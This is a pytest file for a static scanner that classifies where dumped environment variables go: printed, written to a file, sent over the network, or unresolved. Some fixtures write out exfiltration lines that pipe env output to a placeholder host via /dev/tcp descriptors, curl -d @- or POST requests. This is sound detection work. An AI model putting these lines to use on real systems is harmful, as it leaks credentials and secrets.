"""Engine 1.34.0, third leftovers pass over the environment reading, the stream items (spec 3.2 and the amendment of section 25):
where a command's stdout and stderr finally go once its redirects are applied left to right (X1, X5, X7), a captured stream as a
source of the outer tree that is followed (X3, X4), the options that say what is captured (X9, X10) and the callee and the words
of a process the call really starts (X12). Each case is named after its item. Direction: what the reader cannot follow is reported
toward U, never passed and never dropped; a finding the first reading gave on a leaking snippet is kept."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

CP = "const cp = require('child_process');\n"
URL = "'https://h.example/x'"


def one(name: str, text: str) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.sh", text)


def py(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.py", text)


def js(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.js", text)


def last(text: str) -> int:
    return len(text.splitlines())


# --- X1: `>&N` for N of 3 or more is a write, and a send when the descriptor was opened on /dev/tcp or /dev/udp -------------------

@pytest.mark.parametrize("text", [
    "env >&3\n",
    "env 1>&3\n",
    "env >&4\n",
    "env >&9\n",
    "printenv >&3\n",
    "exec 3>&1; env >&3\n",
    "exec 3>&1\nenv >&3\n",
    "env >&3 3>/dev/null\n",            # the copy is made before descriptor 3 is redirected
    "exec 3>/dev/tcp/h.example/80\nenv >&4\n",   # descriptor 4 was not opened on the network
    "env >&$fd\n",                       # a descriptor the reader cannot name is a write at least
])
def test_X1_a_copy_onto_a_descriptor_of_3_or_more_is_a_write(text):
    assert sh(text) == [(last(text), "E1", "write")], text


@pytest.mark.parametrize("text", [
    "exec 3>/dev/tcp/h.example/80; env >&3\n",
    "exec 3>/dev/tcp/h.example/80\nenv >&3\n",
    "exec 3<>/dev/tcp/h.example/80\nenv >&3\n",
    "exec 4>/dev/udp/h.example/53\nenv 1>&4\n",
    "env 3>/dev/tcp/h.example/80 >&3\n",
    "exec {fd}<>/dev/tcp/h.example/80\nenv >&$fd\n",
])
def test_X1_a_copy_onto_a_descriptor_opened_on_the_network_is_a_send(text):
    assert sh(text) == [(last(text), "E1", "send")], text


@pytest.mark.parametrize("text", ["env >&1\n", "env 1>&1\n", "env >&2\n", "env 3>&1\n", "env 2>&3\n"])
def test_X1_a_copy_onto_fd_1_or_2_and_a_redirect_of_another_descriptor_are_no_write(text):
    assert sh(text) == [(1, "E1", "print")], text


# --- X5: the redirects of a command are applied left to right, and only the final target counts -----------------------------------

@pytest.mark.parametrize("text", [
    "env 2>/dev/null >&2\n",             # fd 1 copies fd 2, which is /dev/null by then
    "env 2>&1 >/dev/null\n",
    "env >/dev/null 2>&1\n",
    "env 1>/dev/null 2>&1\n",
    "env >/dev/null >&1\n",              # fd 1 copies itself, and is /dev/null
    "env >out.txt >/dev/null\n",         # the data goes to /dev/null, the first file only gets created
    "env 3>/dev/null >&3\n",
    "env &>/dev/null\n",
])
def test_X5_a_stream_whose_final_target_is_dev_null_is_no_sink(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text", [
    "env >&2 2>/dev/null\n",             # fd 1 copied the original stderr before fd 2 was redirected
    "env 2>&1 >&2\n",
    "env >&2 >&1\n",
    "env >&2 2>&1\n",
    "env > /dev/stderr 2>/dev/null\n",
    "env 2>&2 >&2\n",
])
def test_X5_a_stream_whose_final_target_is_the_original_stderr_is_a_print(text):
    assert sh(text) == [(1, "E1", "print")], text


@pytest.mark.parametrize("text", ["env 2>&1\n", "env 2>/dev/null\n", "env 2>err.txt\n", "env >&1 2>/dev/null\n"])
def test_X5_a_redirect_that_leaves_fd_1_alone_still_prints(text):
    assert sh(text) == [(1, "E1", "print")], text


def test_X5_the_final_target_of_fd_1_decides_a_file_too():
    assert sh("env >/dev/null >out.txt\n") == [(1, "E1", "write")]
    assert sh("env 2>&1 >out.txt\n") == [(1, "E1", "write")]
    assert sh("env 2>err.txt >&2\n") == [(1, "E1", "write")]  # fd 1 copies the file fd 2 was just given


def test_X5_the_stderr_of_a_call_that_captures_it_is_still_no_print_after_a_copy():
    text = "import subprocess\nsubprocess.run('env >&2 2>/dev/null', shell=True, stderr=subprocess.DEVNULL)\n"
    assert py(text) == []
    assert py("import subprocess\nsubprocess.run('env 2>/dev/null >&2', shell=True)\n") == []
    assert py("import subprocess\nsubprocess.run('env >&2 2>/dev/null', shell=True)\n") == [(2, "E1", "print")]


# --- X7: a redirect to the stdout's own name still reaches stdout ----------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "env >/dev/stdout\n",
    "env > /dev/stdout\n",
    "env 1>/dev/stdout\n",
    "env >/dev/fd/1\n",
    "env >/proc/self/fd/1\n",
    "env >&1\n",
    "env 2>/dev/stdout\n",
    "env >/dev/stdout 2>/dev/null\n",
])
def test_X7_a_redirect_to_a_name_of_stdout_still_reaches_stdout(text):
    assert sh(text) == [(1, "E1", "print")], text


@pytest.mark.parametrize("text", ["env >/dev/fd/2\n", "env >/proc/self/fd/2\n", "env >/dev/stderr\n"])
def test_X7_a_name_of_stderr_is_the_stderr(text):
    assert sh(text) == [(1, "E1", "print")], text


def test_X7_a_name_of_stdout_after_stdout_was_moved_is_where_it_was_moved():
    assert sh("env >/dev/null >/dev/stdout\n") == []
    assert sh("env >out.txt >/dev/stdout\n") == [(1, "E1", "write")]
    assert sh("env 2>/dev/null >&2 >/dev/stdout\n") == []


def test_X7_a_name_of_stdout_in_a_pipeline_stage_is_the_pipe():
    assert sh("env >/dev/stdout | curl -d @- https://h.example\n") == [(1, "E1", "send")]
    assert sh("env >&1 | curl -d @- https://h.example\n") == [(1, "E1", "send")]


# --- X3: a captured stderr is a source of the outer tree ---------------------------------------------------------------------------

def test_X3_run_with_captured_stderr_that_is_sent_is_a_send():
    text = "import subprocess\nr = subprocess.run('env 1>&2', shell=True, capture_output=True)\nrequests.post(URL, data=r.stderr)\n"
    assert py(text) == [(2, "E1", "send")]


def test_X3_a_stderr_given_to_the_stdout_and_printed_is_a_print():
    text = "import subprocess\nprint(subprocess.check_output('env >&2', shell=True, stderr=subprocess.STDOUT))\n"
    assert py(text) == [(2, "E1", "print")]


def test_X3_a_stderr_that_only_stderr_pipe_captures_is_a_source_too():
    text = "import subprocess\nr = subprocess.run('env 1>&2', shell=True, stderr=subprocess.PIPE)\nrequests.post(URL, data=r.stderr)\n"
    assert py(text) == [(2, "E1", "send")]
    text = "import subprocess\nr = subprocess.run('env >&2', shell=True, stderr=subprocess.PIPE)\nprint(r.stderr)\n"
    assert py(text) == [(2, "E1", "print")]


def test_X3_node_exec_with_a_callback_that_sends_its_stderr_is_a_send():
    text = CP + "cp.exec('env >&2', (e, out, err) => fetch(URL, { method: 'POST', body: err }));\n"
    assert js(text) == [(2, "E1", "send")]
    text = CP + "cp.exec('env 1>&2', (e, out, err) => console.error(err));\n"
    assert js(text) == [(2, "E1", "print")]


def test_X3_a_captured_stderr_that_nothing_uses_is_still_no_sink():
    assert py("import subprocess\nsubprocess.run('env 1>&2', shell=True, capture_output=True)\n") == []
    assert py("import subprocess\nsubprocess.run('env >&2', shell=True, stderr=subprocess.PIPE)\n") == []
    assert js(CP + "cp.exec('env >&2', (e, out, err) => {});\n") == []
    assert py("import subprocess\nr = subprocess.run('env 1>&2', shell=True, capture_output=True)\n") == []


def test_X3_a_stderr_that_is_discarded_is_still_no_source():
    text = "import subprocess\nr = subprocess.run('env 1>&2', shell=True, stderr=subprocess.DEVNULL)\nrequests.post(URL, data=r)\n"
    assert py(text) == []


def test_X3_the_stdout_of_a_capturing_call_that_is_printed_is_still_a_print():
    text = "import subprocess\nr = subprocess.run('env', shell=True, capture_output=True)\nprint(r.stdout)\n"
    assert py(text) == [(2, "E1", "print")]


# --- X4: the captured output of Node exec, execFile and spawn is followed ---------------------------------------------------------

def test_X4_exec_callback_prints_or_sends_its_stdout():
    assert js(CP + "cp.exec('env', (e, out) => console.log(out));\n") == [(2, "E1", "print")]
    assert js(CP + "cp.exec('env', (e, out) => fetch(URL, { method: 'POST', body: out }));\n") == [(2, "E1", "send")]
    assert js(CP + "cp.execFile('printenv', (e, out) => process.stdout.write(out));\n") == [(2, "E1", "print")]


def test_X4_a_callback_that_is_a_function_of_the_file_is_followed_into_its_parameters():
    assert js(CP + "cp.exec('env', cb);\nfunction cb(e, out) { console.log(out); }\n") == [(2, "E1", "print")]
    assert js(CP + "cp.exec('env', cb);\nfunction cb(e, out, err) { fetch(URL, { method: 'POST', body: out }); }\n") == [(2, "E1", "send")]
    assert js(CP + "cp.exec('env', cb);\nfunction cb(e, out, err) { console.log('done'); }\n") == []


def test_X4_a_callback_that_cannot_be_followed_is_reported_never_dropped():
    assert js(CP + "cp.exec('env', handler);\n") == [(2, "U", "")]
    assert js("import { handler } from './h';\n" + CP + "cp.execFile('printenv', handler);\n") == [(3, "U", "")]
    assert js(CP + "cp.exec('env', (e, out) => save(out));\n") == [(2, "U", "")]
    assert js(CP + "cp.exec('env', (e, out) => { save(out); });\n") == [(2, "U", "")]
    assert js(CP + "cp.exec('env', (e, out, err) => { save(err); });\n") == [(2, "U", "")]


def test_X4_a_callback_that_ignores_its_output_is_no_finding():
    assert js(CP + "cp.exec('env', (e, out) => {});\n") == []
    assert js(CP + "cp.exec('env', () => {});\n") == []


def test_X4_the_stream_of_a_spawn_that_is_piped_to_the_terminal_is_a_print():
    assert js(CP + "cp.spawn('env').stdout.pipe(process.stdout);\n") == [(2, "E1", "print")]
    assert js(CP + "cp.spawn('env >&2', { shell: true }).stderr.pipe(process.stderr);\n") == [(2, "E1", "print")]
    assert js(CP + "const child = cp.spawn('env');\nchild.stdout.pipe(process.stdout);\n") == [(2, "E1", "print")]


def test_X4_the_stream_of_a_spawn_that_is_piped_to_a_file_is_a_write():
    text = CP + "cp.spawn('env').stdout.pipe(fs.createWriteStream('out.txt'));\n"
    assert js(text) == [(2, "E1", "write")]


def test_X4_the_data_event_of_a_spawn_stream_prints_or_sends():
    assert js(CP + "cp.spawn('env').stdout.on('data', d => console.log(d));\n") == [(2, "E1", "print")]
    assert js(CP + "cp.spawn('env').stdout.on('data', d => fetch(URL, { method: 'POST', body: d }));\n") == [(2, "E1", "send")]


def test_X4_a_stream_or_result_that_is_stored_and_passed_on_is_reported_never_dropped():
    assert js(CP + "const child = cp.spawn('env');\ngo(child);\n") == [(2, "U", "")]
    assert js(CP + "const child = cp.spawn('env');\nchild.stdout.on('data', d => save(d));\n") == [(2, "U", "")]
    assert js(CP + "const out = cp.execSync('env');\nsave(out);\n") == [(2, "U", "")]
    assert js(CP + "const out = cp.execSync('env');\nsave(out.toString());\n") == [(2, "U", "")]
    assert js(CP + "save(cp.execSync('env').toString());\n") == [(2, "U", "")]
    assert py("import subprocess\nsave(subprocess.check_output('env', shell=True))\n") == [(2, "U", "")]
    assert py("import subprocess\np = subprocess.Popen('env', shell=True, stdout=subprocess.PIPE)\nsave(p)\n") == [(2, "U", "")]


def test_X4_a_result_that_nothing_reads_stays_no_finding():
    assert js(CP + "const out = cp.execSync('env');\n") == []
    assert js(CP + "cp.spawn('env');\n") == []
    assert js(CP + "cp.exec('env');\n") == []
    assert py("import subprocess\nout = subprocess.check_output('env', shell=True)\n") == []
    assert py("import subprocess\nsubprocess.check_output('env', shell=True)\n") == []


def test_X4_a_result_that_is_stored_and_printed_is_followed():
    assert js(CP + "const out = cp.execSync('env');\nconsole.log(out.toString());\n") == [(2, "E1", "print")]
    assert js(CP + "const child = cp.spawn('env');\nchild.stdout.pipe(process.stdout);\n") == [(2, "E1", "print")]


# --- X9: the stdout= and stderr= values are subprocess's own constants -----------------------------------------------------------

@pytest.mark.parametrize("text", [
    "import subprocess\nsubprocess.run('env', shell=True, stdout=subprocess.PIPE)\n",
    "import subprocess as sp\nsp.run('env', shell=True, stdout=sp.DEVNULL)\n",
    "from subprocess import PIPE, run\nrun('env', shell=True, stdout=PIPE)\n",
    "from subprocess import DEVNULL as NULL, run\nrun('env', shell=True, stdout=NULL)\n",
])
def test_X9_stdout_that_resolves_to_pipe_or_devnull_through_the_imports_is_no_print(text):
    assert py(text) == [], text


@pytest.mark.parametrize("text", [
    "import subprocess\nPIPE = None\nsubprocess.run('env', shell=True, stdout=PIPE)\n",             # a name the file defines
    "import subprocess\nsubprocess.run('env', shell=True, stdout=PIPE)\n",                           # a name no import gives
    "import subprocess, mylib\nsubprocess.run('env', shell=True, stdout=mylib.PIPE)\n",              # another module's constant
    "import subprocess\nfrom mylib import DEVNULL\nsubprocess.run('env', shell=True, stdout=DEVNULL)\n",
    "import subprocess\ndef f(PIPE):\n    subprocess.run('env', shell=True, stdout=PIPE)\n",         # a parameter
    "import subprocess\nsubprocess.run('env', shell=True, stdout=1)\n",
    "import subprocess\nsubprocess.run('env', shell=True, stdout=None)\n",
    "import subprocess\nsubprocess.run('env', shell=True, stdout=sys.stdout)\n",
])
def test_X9_a_stdout_that_is_not_the_subprocess_constant_is_inherited_and_prints(text):
    result = py(text)
    assert result and {reason for _l, reason, _s in result} == {"E1"}, text
    assert {sink for _l, _r, sink in result} == {"print"}, text


@pytest.mark.parametrize("text", [
    "import subprocess\nsubprocess.run('env 1>&2', shell=True, stderr=subprocess.DEVNULL)\n",
    "import subprocess\nsubprocess.run('env 1>&2', shell=True, stderr=subprocess.PIPE)\n",
    "import subprocess\nsubprocess.check_output('env 1>&2', shell=True, stderr=subprocess.STDOUT)\n",
    "from subprocess import check_output, STDOUT\ncheck_output('env 1>&2', shell=True, stderr=STDOUT)\n",
])
def test_X9_a_stderr_that_resolves_to_the_subprocess_constant_is_no_print(text):
    assert py(text) == [], text


@pytest.mark.parametrize("text", [
    "import subprocess, mylib\nsubprocess.check_output('env 1>&2', shell=True, stderr=mylib.DEVNULL)\n",
    "import subprocess\nDEVNULL = open('x')\nsubprocess.check_output('env 1>&2', shell=True, stderr=DEVNULL)\n",
    "import subprocess\nsubprocess.check_output('env 1>&2', shell=True, stderr=STDOUT)\n",
    "import subprocess\nsubprocess.check_output('env 1>&2', shell=True, stderr=f)\n",
])
def test_X9_a_stderr_that_is_not_the_subprocess_constant_is_inherited_and_prints(text):
    assert py(text) == [(2 if text.count("\n") == 2 else 3, "E1", "print")], text


def test_X9_stderr_to_stdout_follows_the_stdout_of_the_call():
    assert py("import subprocess\nsubprocess.run('env 1>&2', shell=True, stderr=subprocess.STDOUT)\n") == [(2, "E1", "print")]
    text = "import subprocess\nsubprocess.run('env 1>&2', shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)\n"
    assert py(text) == []


# --- X10: an options object with a key that is not a plain name or string is read as inherited ------------------------------------

@pytest.mark.parametrize("options", [
    "{ [key]: 'pipe' }",
    "{ ['stdio']: 'pipe' }",
    "{ stdio: 'pipe', [key]: 'inherit' }",
    "{ 1: 'pipe' }",
    "{ stdio() { return 'pipe'; } }",
    "{ get stdio() { return 'pipe'; } }",
    "{ [`stdio`]: 'pipe' }",
])
def test_X10_a_key_that_is_not_a_plain_identifier_or_string_makes_the_options_inherited(options):
    assert js(CP + f"cp.execSync('env', {options});\n") == [(2, "E1", "print")], options
    assert js(CP + f"cp.spawn('env', [], {options});\n") == [(2, "E1", "print")], options
    assert js(CP + f"cp.spawnSync('env', {options});\n") == [(2, "E1", "print")], options


@pytest.mark.parametrize("options", ["{ stdio: 'pipe' }", "{ 'stdio': 'pipe' }", "{ \"stdio\": 'pipe', encoding: 'utf8' }", "{ encoding: 'utf8' }"])
def test_X10_plain_keys_are_still_read(options):
    assert js(CP + f"cp.execSync('env', {options});\n") == [], options


# --- X12: the callee a call resolves to, and the words a Node spawn runs ----------------------------------------------------------

@pytest.mark.parametrize("text", [
    "import subprocess as sp\nsp.run(['env'])\n",
    "from subprocess import run\nrun(['env'])\n",
    "from subprocess import run as go\ngo('env', shell=True)\n",
    "from subprocess import check_call\ncheck_call(['printenv'])\n",
    "from os import system\nsystem('env')\n",
    "import os as o\no.system('env')\n",
    "from subprocess import Popen\nPopen('env', shell=True)\n",
    "import subprocess as sp\nsp.check_call('env 1>&2', shell=True)\n",
])
def test_X12_a_python_call_that_resolves_to_a_process_api_is_read_nested(text):
    assert py(text) == [(2, "E1", "print")], text


@pytest.mark.parametrize("text", [
    "from mylib import run\nrun(['env'])\n",
    "import mylib as sp\nsp.run(['env'])\n",
    "def run(cmd):\n    pass\nrun(['env'])\n",
    "import subprocess\ndef system(cmd):\n    pass\nsystem('env')\n",
    "run = lambda cmd: None\nrun(['env'])\n",
])
def test_X12_a_python_call_that_is_no_process_api_is_not_a_command(text):
    assert py(text) == [], text


def test_X12_a_python_call_that_captures_through_an_alias_is_a_source():
    text = "import subprocess as sp\nprint(sp.check_output('env', shell=True))\n"
    assert py(text) == [(2, "E1", "print")]
    text = "from subprocess import check_output as co\nrequests.post(URL, data=co('env', shell=True))\n"
    assert py(text) == [(2, "E1", "send")]


@pytest.mark.parametrize("text", [
    CP + "cp.spawn('bash', ['-c', 'printenv'], { stdio: 'inherit' });\n",
    CP + "cp.spawnSync('sh', ['-c', 'env'], { stdio: 'inherit' });\n",
    CP + "cp.execFileSync('bash', ['-c', 'env | sort'], { stdio: 'inherit' });\n",
    CP + "cp.spawn('printenv', [], { stdio: 'inherit' });\n",
    CP + "cp.spawn('printenv', ['-0'], { stdio: 'inherit' });\n",
])
def test_X12_the_literal_elements_of_a_spawn_array_are_part_of_the_command(text):
    assert js(text) == [(2, "E1", "print")], text


@pytest.mark.parametrize("text", [
    CP + "cp.spawn('printenv', ['HOME'], { stdio: 'inherit' });\n",
    CP + "cp.spawnSync('printenv', ['HOME', 'PATH'], { stdio: 'inherit' });\n",
    CP + "cp.execFileSync('printenv', ['HOME'], { stdio: 'inherit' });\n",
    CP + "cp.spawn('bash', ['-c', 'printenv HOME'], { stdio: 'inherit' });\n",
])
def test_X12_a_spawn_of_printenv_with_a_name_is_no_whole_form(text):
    assert js(text) == [], text


@pytest.mark.parametrize("text", [
    CP + "cp.spawn('printenv', [name], { stdio: 'inherit' });\n",                    # an element the reader cannot name is a hole
    CP + "cp.spawn('printenv', [process.argv[2]], { stdio: 'inherit' });\n",
    CP + "cp.spawn('printenv', ['-0', name], { stdio: 'inherit' });\n",
    CP + "cp.spawn('printenv', [...names], { stdio: 'inherit' });\n",                # a spread is a hole too, never left out
    CP + "cp.spawn('env', [...names], { stdio: 'inherit' });\n",
    CP + "cp.spawn('env', [name], { stdio: 'inherit' });\n",
    CP + "cp.spawnSync('printenv', [`${name}`], { stdio: 'inherit' });\n",
])
def test_X12_a_spawn_array_with_a_hole_reads_toward_U_never_a_drop(text):
    assert js(text) == [(2, "U", "print")], text


def test_X12_a_spread_in_place_of_the_payload_of_sh_c_is_a_hole_and_a_spread_after_a_literal_payload_is_not():
    assert js(CP + "cp.spawn('sh', ['-c', ...cmds], { stdio: 'inherit' });\n") == []  # no environment reader in it: nothing to report
    assert js(CP + "cp.spawn('sh', ['-c', 'env', ...rest], { stdio: 'inherit' });\n") == [(2, "E1", "print")]  # $0 and up, not the payload


def test_X12_a_resolved_alias_of_child_process_is_read_nested():
    text = "const c = require('child_process');\nc.execSync('env', { stdio: 'inherit' });\n"
    assert js(text) == [(2, "E1", "print")]
    text = "import { spawn as go } from 'node:child_process';\ngo('bash', ['-c', 'env'], { stdio: 'inherit' });\n"
    assert js(text) == [(2, "E1", "print")]


def test_X4_a_callback_that_can_hold_the_output_under_another_name_is_followed():
    send = "fetch(URL, { method: 'POST', body: %s })"
    assert js(CP + "cp.exec('env', (e, ...rest) => " + send % "rest" + ");\n") == [(2, "E1", "send")]
    assert js(CP + "cp.exec('env', function () { " + send % "arguments[1]" + "; });\n") == [(2, "E1", "send")]
    assert js(CP + "cp.exec('env', (e, out = '') => " + send % "out" + ");\n") == [(2, "E1", "send")]
    assert js(CP + "cp.exec('env', (e, ...rest) => { save(rest); });\n") == [(2, "U", "")]
    assert js(CP + "cp.exec('env', function () { save(arguments); });\n") == [(2, "U", "")]
    assert js(CP + "cp.exec('env', (e, ...rest) => {});\n") == []


def test_X4_a_handler_of_a_stored_stream_that_prints_or_sends_links_to_the_stream():
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.on('data', d => console.log(d));\n") == [(2, "E1", "print")]
    text = CP + "const c = cp.spawn('env');\nc.stdout.on('data', d => fetch(URL, { method: 'POST', body: d }));\n"
    assert js(text) == [(2, "E1", "send")]
    assert js(CP + "const c = cp.spawn('env');\nc.stderr.once('data', function (d) { console.error(d); });\n") == [(2, "E1", "print")]
    assert js(CP + "const c = cp.spawn('env');\nother.on('data', d => console.log(d));\n") == []  # nothing reads c


def test_X3_a_write_through_the_method_of_a_call_result_links_a_captured_stderr():
    text = "import subprocess\nr = subprocess.run('env >&2', shell=True, stderr=subprocess.PIPE)\nopen('x', 'w').write(r.stderr.decode())\n"
    assert py(text) == [(2, "E1", "write")]
